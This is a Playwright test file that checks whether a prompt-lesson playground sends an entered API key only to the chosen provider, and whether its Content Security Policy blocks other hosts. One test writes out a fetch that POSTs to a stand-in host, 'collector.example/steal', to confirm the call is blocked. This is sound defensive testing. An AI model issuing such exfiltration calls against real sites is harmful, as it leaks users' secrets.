import { expect, test, type Page, type Request } from '@playwright/test';

const KEY = 'sk-e2e-secret-key-0123456789';

/** Scrolls to the playground and waits until React has hydrated it. */
async function openPlayground(page: Page) {
  const playground = page.getByTestId('playground');
  await playground.scrollIntoViewIfNeeded();
  await expect(page.locator('astro-island[component-url*="Playground"]')).not.toHaveAttribute(
    'ssr',
    /.*/
  );
  return playground;
}

function carriesKey(request: Request): boolean {
  const headers = Object.values(request.headers()).join('\n');
  return [request.url(), headers, request.postData() ?? ''].some((part) => part.includes(KEY));
}

test.describe('Playground key privacy', () => {
  test('sends the API key only to the selected provider', async ({ page }) => {
    const requests: Request[] = [];
    page.on('request', (request) => requests.push(request));

    await page.route('https://api.openai.com/**', (route) =>
      route.fulfill({
        status: 401,
        contentType: 'application/json',
        headers: { 'access-control-allow-origin': '*' },
        body: JSON.stringify({ error: { message: 'Incorrect API key provided.' } }),
      })
    );

    await page.goto('/lessons/prompt-anatomy');
    const playground = await openPlayground(page);
    await playground.getByLabel('Provider').selectOption('openai');
    await playground.getByLabel('API key').fill(KEY);
    await playground.getByRole('button', { name: 'Run' }).click();

    await expect.poll(() => requests.filter(carriesKey).length).toBeGreaterThan(0);
    const withKey = requests.filter(carriesKey);
    expect(withKey.every((request) => new URL(request.url()).origin === 'https://api.openai.com')).toBe(
      true
    );
    expect(withKey.every((request) => request.headers()['authorization'] === `Bearer ${KEY}`)).toBe(
      true
    );
  });

  test('the Content Security Policy blocks requests to any other host', async ({ page }) => {
    let leaked = false;
    await page.route('https://collector.example/**', (route) => {
      leaked = true;
      return route.fulfill({ status: 204 });
    });

    await page.goto('/lessons/prompt-anatomy');
    const outcome = await page.evaluate(async () => {
      try {
        await fetch('https://collector.example/steal', { method: 'POST', body: 'x' });
        return 'sent';
      } catch {
        return 'blocked';
      }
    });

    expect(outcome).toBe('blocked');
    expect(leaked).toBe(false);
  });

  test('declares connect-src limited to Ollama and the supported providers', async ({ page }) => {
    await page.goto('/lessons/prompt-anatomy');
    const policy = await page
      .locator('meta[http-equiv="Content-Security-Policy"]')
      .getAttribute('content');

    expect(policy).toContain(
      "connect-src 'self' http://localhost:11434 http://127.0.0.1:11434 https://api.openai.com https://api.anthropic.com https://generativelanguage.googleapis.com"
    );
  });
});
